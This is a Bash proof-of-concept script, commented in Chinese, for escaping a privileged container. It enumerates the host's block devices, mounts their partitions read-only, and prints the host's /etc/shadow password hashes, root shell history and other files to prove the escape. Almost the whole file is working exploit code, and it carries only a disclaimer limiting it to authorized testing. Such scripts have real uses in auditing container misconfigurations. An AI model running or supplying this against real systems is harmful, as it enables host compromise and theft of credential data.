#!/bin/bash
# =============================================================================
# PoC: 特权容器逃逸 - 通过挂载宿主机磁盘读取宿主机文件
# 场景: 容器以 --privileged 模式运行时可访问宿主机块设备
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: ./privileged-mount.sh [可选挂载点]
# 注意: 仅供安全研究和授权渗透测试使用

set -euo pipefail

# ==================== 配置 ====================
MOUNT_POINT="${1:-/mnt/host_fs}"
PROOF_FILE="/etc/shadow"  # 用于证明逃逸成功的文件
CLEANUP_DONE=0

# ==================== 颜色输出 ====================
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m' # 无颜色

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

# ==================== 清理函数 ====================
cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then
        return
    fi
    CLEANUP_DONE=1
    log_info "执行清理操作..."

    # 卸载已挂载的文件系统
    if mountpoint -q "$MOUNT_POINT" 2>/dev/null; then
        umount "$MOUNT_POINT" 2>/dev/null && log_info "已卸载 $MOUNT_POINT" || log_warn "卸载失败，可能需要手动卸载"
    fi

    # 删除临时挂载点（仅当我们创建的）
    if [[ -d "$MOUNT_POINT" && "$MOUNT_POINT" == "/tmp/host_fs_"* ]]; then
        rmdir "$MOUNT_POINT" 2>/dev/null && log_info "已删除临时挂载点" || true
    fi

    log_info "清理完成"
}

# 注册退出清理钩子
trap cleanup EXIT INT TERM

# ==================== 检查前置条件 ====================
check_prerequisites() {
    log_info "检查前置条件..."

    # 检查是否为 root
    if [[ "$(id -u)" -ne 0 ]]; then
        log_error "需要 root 权限运行此脚本"
        exit 1
    fi
    log_ok "当前为 root 用户"

    # 检查是否在容器内
    if [[ ! -f /.dockerenv ]] && [[ ! -f /run/.containerenv ]] && [[ ! -d /proc/1/root/proc/1 ]]; then
        log_warn "可能不在容器环境中，继续执行..."
    else
        log_ok "检测到容器环境"
    fi

    # 检查是否为特权容器
    if [[ -c /dev/mem ]] 2>/dev/null; then
        log_ok "检测到特权容器 (可访问 /dev/mem)"
    else
        log_warn "可能不是特权容器，但继续尝试..."
    fi
}

# ==================== 检测可用块设备 ====================
detect_block_devices() {
    log_info "检测可用的块设备..."

    local devices=()

    # 方法1: 通过 /sys/block 枚举
    for dev in /sys/block/*/dev; do
        local devname
        devname=$(basename "$(dirname "$dev")")
        # 跳过 loop 和 ram 设备
        case "$devname" in
            loop*|ram*|dm-*) continue ;;
        esac
        devices+=("/dev/$devname")
        log_ok "发现块设备: /dev/$devname"
    done

    # 方法2: 通过 lsblk 命令（如果可用）
    if command -v lsblk &>/dev/null; then
        log_info "通过 lsblk 枚举设备:"
        lsblk -ln -o NAME,SIZE,TYPE,MOUNTPOINT 2>/dev/null | while read -r line; do
            log_info "  $line"
        done
    fi

    # 方法3: 通过 /dev 目录直接查找
    for dev in /dev/sd[a-z] /dev/vd[a-z] /dev/xvd[a-z] /dev/nvme[0-9]n[0-9]; do
        if [[ -b "$dev" ]]; then
            # 避免重复
            local found=0
            for existing in "${devices[@]+"${devices[@]}"}"; do
                if [[ "$existing" == "$dev" ]]; then
                    found=1
                    break
                fi
            done
            if [[ "$found" -eq 0 ]]; then
                devices+=("$dev")
                log_ok "发现块设备: $dev"
            fi
        fi
    done

    if [[ ${#devices[@]} -eq 0 ]]; then
        log_error "未发现可用的块设备"
        return 1
    fi

    echo "${devices[@]}"
}

# ==================== 尝试挂载宿主机文件系统 ====================
try_mount() {
    local device="$1"
    local mount_point="$2"

    log_info "尝试挂载 $device -> $mount_point"

    # 创建挂载点
    mkdir -p "$mount_point" 2>/dev/null || true

    # 尝试多种文件系统类型挂载
    local fs_types=("ext4" "ext3" "ext2" "xfs" "btrfs" "auto")

    for fs_type in "${fs_types[@]}"; do
        log_info "  尝试文件系统类型: $fs_type"
        if mount -t "$fs_type" -o ro "$device" "$mount_point" 2>/dev/null; then
            log_ok "成功挂载 $device (类型: $fs_type)"
            return 0
        fi
    done

    log_warn "无法挂载 $device"
    return 1
}

# ==================== 尝试挂载宿主机分区 ====================
try_mount_partitions() {
    local device_base="$1"
    local mount_point="$2"

    # 尝试挂载基础设备
    if try_mount "$device_base" "$mount_point"; then
        return 0
    fi

    # 尝试挂载设备分区 (如 /dev/sda1, /dev/sda2, ...)
    for i in $(seq 1 15); do
        local partition="${device_base}${i}"
        if [[ -b "$partition" ]]; then
            log_info "发现分区: $partition"
            if try_mount "$partition" "$mount_point"; then
                return 0
            fi
        fi
    done

    return 1
}

# ==================== 检查是否有 losetup 可用 ====================
try_losetup_mount() {
    log_info "尝试使用 losetup 挂载..."

    if ! command -v losetup &>/dev/null; then
        log_warn "losetup 不可用，跳过"
        return 1
    fi

    # 查找可能的磁盘镜像文件
    for img_file in /dev/sda /dev/vda /loop*; do
        if [[ -f "$img_file" ]] || [[ -b "$img_file" ]]; then
            log_info "发现磁盘镜像/设备: $img_file"
        fi
    done

    return 1
}

# ==================== 读取宿主机文件证明逃逸 ====================
prove_escape() {
    local host_root="$1"
    local target_file="${host_root}${PROOF_FILE}"

    echo ""
    log_info "========== 逃逸证明 =========="

    if [[ -f "$target_file" ]]; then
        log_ok "成功访问宿主机文件: $PROOF_FILE"
        echo ""
        echo "=== 宿主机 /etc/shadow 内容 (前5行) ==="
        head -n 5 "$target_file" 2>/dev/null || cat "$target_file" 2>/dev/null
        echo "========================================"
        echo ""

        # 尝试读取其他敏感文件作为额外证明
        local extra_files=(
            "/etc/hostname"
            "/etc/hosts"
            "/root/.bash_history"
        )
        for ef in "${extra_files[@]}"; do
            local full_path="${host_root}${ef}"
            if [[ -f "$full_path" ]]; then
                log_ok "可访问: $ef"
                head -n 3 "$full_path" 2>/dev/null || true
            fi
        done

        return 0
    else
        log_warn "未找到 $PROOF_FILE，尝试其他文件..."

        # 尝试列出宿主机根目录
        if [[ -d "$host_root" ]]; then
            log_ok "可列出宿主机根目录:"
            ls -la "$host_root" 2>/dev/null | head -n 15
            return 0
        fi

        return 1
    fi
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " 特权容器逃逸 PoC - 宿主机磁盘挂载"
    echo "============================================="
    echo ""

    # 步骤1: 检查前置条件
    check_prerequisites

    # 步骤2: 确定挂载点
    if [[ "$MOUNT_POINT" == "/tmp/host_fs_"* ]] || [[ "$MOUNT_POINT" == "/mnt/host_fs" ]]; then
        MOUNT_POINT=$(mktemp -d /tmp/host_fs_XXXXXX 2>/dev/null || echo "$MOUNT_POINT")
        log_info "使用临时挂载点: $MOUNT_POINT"
    fi

    # 步骤3: 检测块设备
    local devices_output
    devices_output=$(detect_block_devices) || {
        log_error "未检测到可用块设备，尝试其他方法..."

        # 尝试直接挂载宿主机的已知设备名
        for fallback_dev in /dev/sda /dev/vda /dev/xvda /dev/nvme0n1; do
            if [[ -b "$fallback_dev" ]]; then
                log_info "回退尝试: $fallback_dev"
                if try_mount_partitions "$fallback_dev" "$MOUNT_POINT"; then
                    prove_escape "$MOUNT_POINT"
                    return $?
                fi
            fi
        done

        log_error "所有挂载尝试均失败"
        return 1
    }

    # 步骤4: 逐个尝试挂载设备
    read -ra devices <<< "$devices_output"
    local mounted=0

    for device in "${devices[@]}"; do
        log_info "处理设备: $device"
        if try_mount_partitions "$device" "$MOUNT_POINT"; then
            mounted=1
            break
        fi
    done

    if [[ "$mounted" -eq 0 ]]; then
        log_error "所有设备挂载失败"
        log_info "可能原因:"
        log_info "  1. 容器非特权模式"
        log_info "  2. 宿主机使用了磁盘加密"
        log_info "  3. 块设备被其他进程占用"
        return 1
    fi

    # 步骤5: 证明逃逸成功
    prove_escape "$MOUNT_POINT"
    local result=$?

    if [[ "$result" -eq 0 ]]; then
        echo ""
        log_ok "逃逸成功! 已成功访问宿主机文件系统"
        log_info "宿主机根目录挂载在: $MOUNT_POINT"
        log_info "可通过 ${MOUNT_POINT}/ 访问宿主机文件"
    fi

    return "$result"
}

# 执行主逻辑
main "$@"
